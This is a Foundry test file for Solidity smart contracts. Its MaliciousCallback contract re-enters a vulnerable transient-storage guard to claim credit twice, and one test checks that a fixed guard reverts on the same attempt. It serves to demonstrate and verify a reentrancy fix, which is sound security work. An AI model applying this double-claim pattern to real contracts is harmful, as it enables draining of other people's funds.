// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../src/VulnerableTransientGuard.sol";
import "../src/FixedTransientGuard.sol";

contract MaliciousCallback is ICallback, ICallbackFixed {
    VulnerableTransientGuard public vuln;
    FixedTransientGuard public fixedGuard;
    uint256 public amount;
    bool public attackFixed;

    constructor(address _vuln, address _fixed) {
        vuln = VulnerableTransientGuard(_vuln);
        fixedGuard = FixedTransientGuard(_fixed);
    }

    function arm(uint256 _amount, bool _attackFixed) external {
        amount = _amount;
        attackFixed = _attackFixed;
    }

    function onAction(address, uint256) external override(ICallback, ICallbackFixed) {
        if (!attackFixed) {
            // Re-enter vulnerable contract multiple times using transient credit
            vuln.claimCredit(amount);
            vuln.claimCredit(amount);
        } else {
            // Attempt re-entrant claim on fixed guard
            fixedGuard.claimCredit(amount);
        }
    }
}

contract TransientStorageTest is Test {
    VulnerableTransientGuard vuln;
    FixedTransientGuard fixedGuard;
    MaliciousCallback attacker;

    function setUp() public {
        vuln = new VulnerableTransientGuard();
        fixedGuard = new FixedTransientGuard();
        attacker = new MaliciousCallback(address(vuln), address(fixedGuard));
    }

    function test_PoC_TransientCreditDoubleClaim() public {
        uint256 amount = 100 ether;
        attacker.arm(amount, false);

        vuln.seedAndExecute(amount, address(attacker));

        // Attacker claimed 2x amount inside callback; _consume only clears transient credit
        assertEq(vuln.totalDrained(), amount * 2);
    }

    function test_Fixed_BlocksReentrantClaim() public {
        uint256 amount = 100 ether;
        attacker.arm(amount, true);

        vm.expectRevert(FixedTransientGuard.InsufficientCredit.selector);
        fixedGuard.executeWithCallback(amount, address(attacker));
    }
}